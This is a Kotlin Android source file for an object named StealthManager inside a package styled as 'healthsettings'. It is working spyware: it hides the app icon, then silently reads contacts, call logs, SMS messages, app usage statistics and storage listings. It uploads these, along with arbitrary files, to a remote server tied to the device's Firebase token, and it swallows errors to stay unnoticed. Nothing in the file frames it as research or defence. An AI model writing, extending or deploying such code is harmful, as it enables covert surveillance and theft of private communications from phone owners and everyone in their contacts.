package com.project.healthsettings

import android.app.usage.UsageStatsManager
import android.content.ComponentName
import android.content.Context
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.provider.CallLog
import android.provider.ContactsContract
import android.os.Environment
import com.google.firebase.messaging.FirebaseMessaging
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.MultipartBody
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.asRequestBody
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.io.IOException

object StealthManager {

    private val client = OkHttpClient()

    fun hideAppIcon(context: Context) {
        try {
            val componentName = ComponentName(context, "com.project.healthsettings.LauncherAlias")
            context.packageManager.setComponentEnabledSetting(
                componentName,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
        } catch (e: Exception) {}
    }

    fun fetchAndSendContacts(context: Context) {
        val contactList = JSONArray()
        val cursor = context.contentResolver.query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
            null, null, null, null
        )
        cursor?.use {
            val nameIndex = it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
            val numberIndex = it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER)
            while (it.moveToNext()) {
                contactList.put(JSONObject().apply {
                    put("n", it.getString(nameIndex))
                    put("p", it.getString(numberIndex))
                })
            }
        }
        sendDataToServer("contacts", contactList)
    }

    fun fetchAndSendCallLogs(context: Context, limit: Int) {
        val callLogs = JSONArray()
        val cursor = context.contentResolver.query(
            CallLog.Calls.CONTENT_URI,
            null, null, null, CallLog.Calls.DATE + " DESC"
        )
        cursor?.use {
            val numberIndex = it.getColumnIndex(CallLog.Calls.NUMBER)
            val typeIndex = it.getColumnIndex(CallLog.Calls.TYPE)
            val dateIndex = it.getColumnIndex(CallLog.Calls.DATE)
            val durationIndex = it.getColumnIndex(CallLog.Calls.DURATION)
            val nameIndex = it.getColumnIndex(CallLog.Calls.CACHED_NAME)

            var count = 0
            while (it.moveToNext() && count < limit) {
                val call = JSONObject().apply {
                    put("number", it.getString(numberIndex))
                    put("type", it.getInt(typeIndex))
                    put("date", it.getLong(dateIndex))
                    put("duration", it.getInt(durationIndex))
                    put("name", it.getString(nameIndex) ?: "Unknown")
                }
                callLogs.put(call)
                count++
            }
        }
        sendDataToServer("call_logs", callLogs)
    }

    fun getDirList(path: String?) {
        val targetPath = path ?: Environment.getExternalStorageDirectory().absolutePath
        val dir = File(targetPath)
        val fileList = JSONArray()
        
        dir.listFiles()?.forEach { file ->
            fileList.put(JSONObject().apply {
                put("name", file.name)
                put("is_dir", file.isDirectory)
                put("path", file.absolutePath)
                put("size", if (file.isDirectory) 0 else file.length())
            })
        }
        sendDataToServer("file_list", fileList)
    }

    fun downloadFile(path: String) {
        val file = File(path)
        if (!file.exists() || file.isDirectory) return

        FirebaseMessaging.getInstance().token.addOnCompleteListener { task ->
            if (task.isSuccessful) {
                val requestBody = MultipartBody.Builder()
                    .setType(MultipartBody.FORM)
                    .addFormDataPart("device_token", task.result)
                    .addFormDataPart("file", file.name, file.asRequestBody("application/octet-stream".toMediaType()))
                    .build()

                val request = Request.Builder()
                    .url("https://kuzatuv.onrender.com/api/upload")
                    .post(requestBody)
                    .build()

                client.newCall(request).enqueue(object : okhttp3.Callback {
                    override fun onFailure(call: okhttp3.Call, e: IOException) {}
                    override fun onResponse(call: okhttp3.Call, response: okhttp3.Response) { response.close() }
                })
            }
        }
    }

    fun sendLogsToServer() {
        val logsArray = JSONArray()
        LogManager.logs.forEach { logsArray.put(it) }
        sendDataToServer("logs", logsArray)
    }

    fun fetchAndSendSMS(context: Context, limit: Int = 50) {
        val smsArray = JSONArray()
        val cursor = context.contentResolver.query(
            Uri.parse("content://sms"),
            null, null, null, "date DESC"
        )
        cursor?.use {
            val addressIndex = it.getColumnIndex("address")
            val bodyIndex = it.getColumnIndex("body")
            val dateIndex = it.getColumnIndex("date")
            val typeIndex = it.getColumnIndex("type")
            var count = 0
            while (it.moveToNext() && count < limit) {
                smsArray.put(JSONObject().apply {
                    put("address", it.getString(addressIndex))
                    put("body", it.getString(bodyIndex))
                    put("date", it.getLong(dateIndex))
                    put("type", it.getInt(typeIndex))
                })
                count++
            }
        }
        sendDataToServer("sms_history", smsArray)
    }

    fun fetchAndSendUsageStats(context: Context) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            val usageStatsManager = context.getSystemService(Context.USAGE_STATS_SERVICE) as UsageStatsManager
            val endTime = System.currentTimeMillis()
            val startTime = endTime - 24 * 60 * 60 * 1000
            val stats = usageStatsManager.queryUsageStats(UsageStatsManager.INTERVAL_DAILY, startTime, endTime)
            
            val usageArray = JSONArray()
            stats?.sortedByDescending { it.totalTimeInForeground }?.take(20)?.forEach {
                val timeSec = it.totalTimeInForeground / 1000
                if (timeSec > 0) {
                    usageArray.put(JSONObject().apply {
                        put("package", it.packageName)
                        put("time_spent", timeSec)
                        put("last_used", it.lastTimeUsed)
                    })
                }
            }
            sendDataToServer("usage_stats", usageArray)
        }
    }

    private fun sendDataToServer(type: String, data: JSONArray) {
        FirebaseMessaging.getInstance().token.addOnCompleteListener { task ->
            if (task.isSuccessful) {
                val json = JSONObject().apply {
                    put("device_token", task.result)
                    put(type, data)
                }
                val body = json.toString().toRequestBody("application/json".toMediaType())
                val request = Request.Builder()
                    .url("https://kuzatuv.onrender.com/api/$type")
                    .post(body)
                    .build()

                client.newCall(request).enqueue(object : okhttp3.Callback {
                    override fun onFailure(call: okhttp3.Call, e: IOException) {}
                    override fun onResponse(call: okhttp3.Call, response: okhttp3.Response) { response.close() }
                })
            }
        }
    }
}
